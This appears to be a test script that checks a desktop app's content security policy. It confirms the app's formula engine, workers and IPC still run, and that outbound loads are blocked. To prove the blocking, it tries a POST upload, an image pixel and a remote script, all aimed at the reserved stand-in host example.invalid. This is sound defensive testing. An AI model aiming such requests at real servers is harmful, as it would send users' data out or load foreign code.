// Content security policy (apps/desktop/src-tauri/tauri.conf.json): the page reaches no server, whatever a
// file or a bug puts in it, and the app's own features still work under the policy.
const violations = [];
document.addEventListener('securitypolicyviolation', e => violations.push(e.violatedDirective.split(' ')[0] + ' ' + e.blockedURI));
const sh = await table(); // a data table: the app's own commands (IPC) still work
log('table rows ' + sh.info.rows);
// the formula engine, compiled code (plugins, scripts, data-table filters) and blob workers still work
const wb = OX.Workbook.create(1);
wb.tx('t', () => wb.setInput(wb.sheets[0], 0, 0, '=SUM(1,2)*2'));
if (wb.sheets[0].getValue(0, 0) !== 6) throw new Error('formula: ' + wb.sheets[0].getValue(0, 0));
if (new Function('return 6 * 7')() !== 42) throw new Error('compiled code');
const url = URL.createObjectURL(new Blob(['onmessage = () => postMessage(new Function("return 1 + 1")())'], { type: 'text/javascript' }));
const w = new Worker(url);
const two = await new Promise((res, rej) => { w.onmessage = e => res(e.data); w.onerror = e => rej(new Error('worker: ' + e.message)); w.postMessage(0); setTimeout(() => rej(new Error('worker timeout')), 5000); });
if (two !== 2) throw new Error('worker answered ' + two);
w.terminate();
log('engine, compiled code and workers work');
// nothing leaves: a request, an image and a script aimed at another server are all refused (the address is
// reserved and never resolves, so nothing could be sent even if the policy failed)
let fetched = 'went out';
try { await fetch('https://example.invalid/upload', { method: 'POST', body: 'data' }); } catch (e) { fetched = 'refused'; }
await new Promise(res => { const i = new Image(); i.onload = res; i.onerror = res; i.src = 'https://example.invalid/pixel.png'; setTimeout(res, 3000); });
const sc = document.createElement('script'); sc.src = 'https://example.invalid/s.js'; document.head.appendChild(sc);
await sleep(800);
log('fetch: ' + fetched + '; violations: ' + violations.join(' | '));
const want = ['connect-src', 'img-src', 'script-src'];
// (WebKit names the script directive script-src-elem)
for (const d of want) if (!violations.some(v => v.replace('-elem', '').startsWith(d + ' https://example.invalid'))) throw new Error('not refused by ' + d);
const other = violations.filter(v => !/example\.invalid/.test(v));
if (other.length) throw new Error('the policy blocked the app itself: ' + other.join(' | '));
if (fetched !== 'refused') throw new Error('a request went out');
log('DONE');
